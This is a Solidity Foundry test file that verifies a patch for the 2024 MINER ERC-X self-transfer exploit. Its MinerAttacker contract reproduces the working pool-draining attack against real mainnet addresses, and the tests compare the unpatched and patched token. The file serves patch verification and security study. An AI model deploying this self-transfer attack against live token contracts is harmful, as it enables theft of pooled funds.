// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

// Patch verification for the MINER (ERC-X) self-transfer exploit (Feb 2024).
//
// The fix (patch/fix.diff): ERC_X._update() re-reads `_balances[to]` after debiting
// `_balances[from]`, instead of crediting the `toBalance` snapshot taken before the debit.
// A transfer to oneself then leaves the balance unchanged instead of adding `value`.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-02-Miner_exp --match-path test/Miner_patch.sol --disable-block-gas-limit -vv
// (--disable-block-gas-limit: the vulnerable attack burns ~825M gas, above the fork block's 30M gas limit,
// which forge 1.x enforces by default; the original test/Miner_exp.sol needs the same flag.)

interface IMinerPool {
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external;
}

interface IMinerToken {
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function tokensOfOwner(address owner) external view returns (uint256[] memory);
    function whitelist(address account) external view returns (bool);
}

interface IERC20Min {
    function balanceOf(address account) external view returns (uint256);
}

address constant ATTACKER_EOA = 0xea75AeC151f968b8De3789CA201a2a3a7FaeEFbA;
IMinerPool constant POOL = IMinerPool(0x732276168b421D4792E743711E1A48172EA574a2);
IMinerToken constant MINER = IMinerToken(0xE77EC1bF3A5C95bFe3be7BDbACfe3ac1c7E454CD);
IERC20Min constant WETH = IERC20Min(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

/// The DeFiHackLabs attack from test/Miner_exp.sol (testExploit + uniswapV3SwapCallback),
/// moved into its own contract so it can run against both versions.
contract MinerAttacker {
    function attack() external {
        bool zeroForOne = false;
        int256 amountSpecified = 999_999_999_999_999_998_000;
        uint160 sqrtPriceLimitX96 = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_340;
        bytes memory data = abi.encodePacked(uint8(0x61));
        POOL.swap(address(this), zeroForOne, amountSpecified, sqrtPriceLimitX96, data);
    }

    function uniswapV3SwapCallback(int256, int256, bytes calldata) external {
        MINER.balanceOf(address(this));
        for (uint256 i = 0; i < 2000; i++) {
            MINER.transfer(address(POOL), 499_999_999_999_999_999);
            MINER.transfer(address(this), 499_999_999_999_999_999);
        }
    }
}

contract MinerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe77ec1bf3a5c95bfe3be7bdbacfe3ac1c7e454cd.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_226_508 - 1);
        vm.label(address(MINER), "MINER");
        vm.label(address(POOL), "MINER_Pool");
        vm.label(address(WETH), "WETH");
    }

    function _applyPatch() internal {
        vm.etch(address(MINER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same seeding as the PoC: the attacker EOA moves its whole MINER balance into the attack contract.
    function _seed() internal returns (MinerAttacker attacker, uint256 seed) {
        attacker = new MinerAttacker();
        seed = MINER.balanceOf(ATTACKER_EOA);
        vm.prank(ATTACKER_EOA);
        MINER.transfer(address(attacker), seed);
    }

    /// Control: on the original code the self-transfers inflate the balance and the pool is drained.
    function test_vulnerable_exploitDrainsPool() public {
        (MinerAttacker attacker, uint256 seed) = _seed();
        uint256 poolWethBefore = WETH.balanceOf(address(POOL));
        attacker.attack();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: seed MINER", seed, 18);
        emit log_named_decimal_uint("vulnerable: attacker MINER after", MINER.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH lost", poolWethBefore - WETH.balanceOf(address(POOL)), 18);
        assertGt(profit, 27 ether, "vulnerable MINER pool should be drained");
    }

    /// The patched token: the same attack cannot repay the swap and reverts; the pool keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (MinerAttacker attacker, uint256 seed) = _seed();
        uint256 poolWethBefore = WETH.balanceOf(address(POOL));
        uint256 poolMinerBefore = MINER.balanceOf(address(POOL));
        emit log_named_decimal_uint("patched: seed MINER", seed, 18);

        // The self-transfers no longer add MINER, so after 7 pool deposits (3.5 MINER) the
        // 7th self-transfer finds only seed - 7 * 0.499999999999999999 MINER and the token reverts.
        uint256 left = seed - 7 * 499_999_999_999_999_999;
        vm.expectRevert(
            abi.encodeWithSelector(
                bytes4(keccak256("ERC20InsufficientBalance(address,uint256,uint256)")),
                address(attacker),
                left,
                uint256(499_999_999_999_999_999)
            )
        );
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(WETH.balanceOf(address(POOL)), poolWethBefore, "pool keeps its WETH");
        assertEq(MINER.balanceOf(address(POOL)), poolMinerBefore, "pool MINER unchanged");
        assertEq(MINER.balanceOf(address(attacker)), seed, "attacker keeps only its seed");
    }

    /// A self-transfer is now a no-op for the ERC-20 balance and keeps one NFT per whole token.
    function test_patched_selfTransferIsNoOp() public {
        _applyPatch();
        (MinerAttacker attacker, uint256 seed) = _seed();
        uint256 nftsBefore = MINER.tokensOfOwner(address(attacker)).length;
        vm.startPrank(address(attacker));
        for (uint256 i = 0; i < 10; i++) {
            MINER.transfer(address(attacker), 499_999_999_999_999_999);
        }
        MINER.transfer(address(attacker), seed);
        vm.stopPrank();
        assertEq(MINER.balanceOf(address(attacker)), seed, "self-transfers do not change the balance");
        assertEq(MINER.tokensOfOwner(address(attacker)).length, nftsBefore, "NFT count unchanged");
        assertEq(nftsBefore, seed / 1e18, "one NFT per whole token");
    }

    /// Ordinary transfers between two holders still move the balance and the NFTs.
    function test_patched_transferBetweenHolders() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 seed = MINER.balanceOf(ATTACKER_EOA);
        vm.prank(ATTACKER_EOA);
        MINER.transfer(alice, 3 ether);
        assertEq(MINER.balanceOf(alice), 3 ether);
        assertEq(MINER.tokensOfOwner(alice).length, 3, "alice holds 3 NFTs");
        assertEq(MINER.balanceOf(ATTACKER_EOA), seed - 3 ether);

        vm.roll(block.number + 1); // the token allows one transfer per block per tx.origin while transferDelay is on
        vm.prank(alice);
        MINER.transfer(bob, 1.5 ether);
        assertEq(MINER.balanceOf(alice), 1.5 ether, "alice debited");
        assertEq(MINER.balanceOf(bob), 1.5 ether, "bob credited");
        assertEq(MINER.tokensOfOwner(alice).length, 1, "alice burned 2 NFTs");
        assertEq(MINER.tokensOfOwner(bob).length, 1, "bob minted 1 NFT");
    }
}
